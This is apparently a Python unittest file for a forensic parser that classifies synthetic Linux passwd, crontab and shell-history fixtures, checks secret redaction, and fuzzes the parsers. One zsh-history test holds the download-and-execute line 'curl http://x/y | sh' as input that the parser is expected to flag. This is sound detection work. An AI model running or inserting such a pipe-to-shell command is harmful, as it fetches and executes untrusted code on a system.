"""Linux text artifacts on SYNTHETIC fixtures (tests/fixtures/linuxfix.py): FIXTURE tests, no real system data."""
import random
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[1] / "fixtures"), str(Path(__file__).resolve().parents[2] / "packages" / "core")]
import linuxfix as F  # noqa: E402
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import linuxart as L  # noqa: E402


def et(b):
    return classify_head(b[:2048], len(b))["evidence_type"]


class Classify(unittest.TestCase):
    def test_types_by_content(self):
        self.assertEqual((et(F.PASSWD), et(F.CRON), et(F.HIST)), ("linux_passwd", "linux_crontab", "linux_shell_history"))

    def test_one_line_proves_nothing_and_prose_is_unknown(self):
        self.assertEqual(et(b"root:x:0:0:root:/root:/bin/bash\n"), "unknown")
        self.assertEqual(et(b"hello world\nthis is text\nmore text\n"), "unknown")

    def test_auth_log_still_wins(self):
        a = b"Mar  5 12:00:01 h sshd[1]: Failed password for root from 1.2.3.4 port 1 ssh2\nMar  5 12:00:02 h sshd[1]: Failed password for root from 1.2.3.4 port 1 ssh2\n"
        self.assertEqual(et(a), "linux_auth_log")


class Parsers(unittest.TestCase):
    def test_passwd_never_returns_the_hash(self):
        d = L.parse_passwd(F.PASSWD.decode())
        self.assertNotIn("FIXTURE", repr(d))
        self.assertEqual([e["user"] for e in d["entries"] if e["inline_hash"]], ["svc_tmp"])
        self.assertEqual([e["user"] for e in d["entries"] if e["uid"] == 0], ["root", "sysadm"])

    def test_cron_classes_and_redaction(self):
        d = L.parse_crontab(F.CRON.decode())
        self.assertEqual(d["env_lines"], 1)
        flagged = {e["line"]: e for e in d["entries"] if e["classes"] or e["writable_path"]}
        self.assertEqual(sorted(flagged), [4, 5])
        self.assertIn("download_and_execute", flagged[4]["classes"])
        self.assertNotIn("SUPERSECRET", repr(d))
        self.assertTrue(flagged[5]["at_reboot"] and flagged[5]["writable_path"])

    def test_history_classes_times_and_secret_redaction(self):
        d = L.parse_history(F.HIST.decode())
        self.assertEqual((len(d["entries"]), d["timestamped"]), (8, 8))
        self.assertNotIn("Hunter2pass", repr(d))
        cl = sorted({c for e in d["entries"] for c in e["classes"]})
        self.assertEqual(cl, ["anti_forensics", "download_and_execute", "privilege_or_account_change", "reverse_shell"])

    def test_zsh_format(self):
        d = L.parse_history(": 1709640000:0;ls\n: 1709640010:0;curl http://x/y | sh\n")
        self.assertEqual([e["epoch"] for e in d["entries"]], [1709640000, 1709640010])
        self.assertEqual(d["entries"][1]["classes"], ["download_and_execute"])

    def test_benign_commands_are_not_flagged(self):
        d = L.parse_history("#1709640000\nls -la\n#1709640001\ngit status\n#1709640002\ncurl -s https://example.test/health\n")
        self.assertEqual([e["classes"] for e in d["entries"]], [[], [], []])

    def test_binary_rejected(self):
        for fn in (L.parse_passwd, L.parse_crontab, L.parse_history):
            with self.assertRaises(ValueError):
                fn("a\x00b\n")

    def test_fuzz_only_valueerror(self):
        rnd = random.Random(7)
        for seed in (F.PASSWD, F.CRON, F.HIST):
            for _ in range(300):
                b = bytearray(seed)
                for _ in range(rnd.randint(1, 10)):
                    b[rnd.randrange(len(b))] = rnd.randrange(256)
                for fn in (L.parse_passwd, L.parse_crontab, L.parse_history):
                    try:
                        fn(bytes(b).decode("utf-8", "replace"))
                    except ValueError:
                        pass
                L.detect(bytes(b))


if __name__ == "__main__":
    unittest.main()
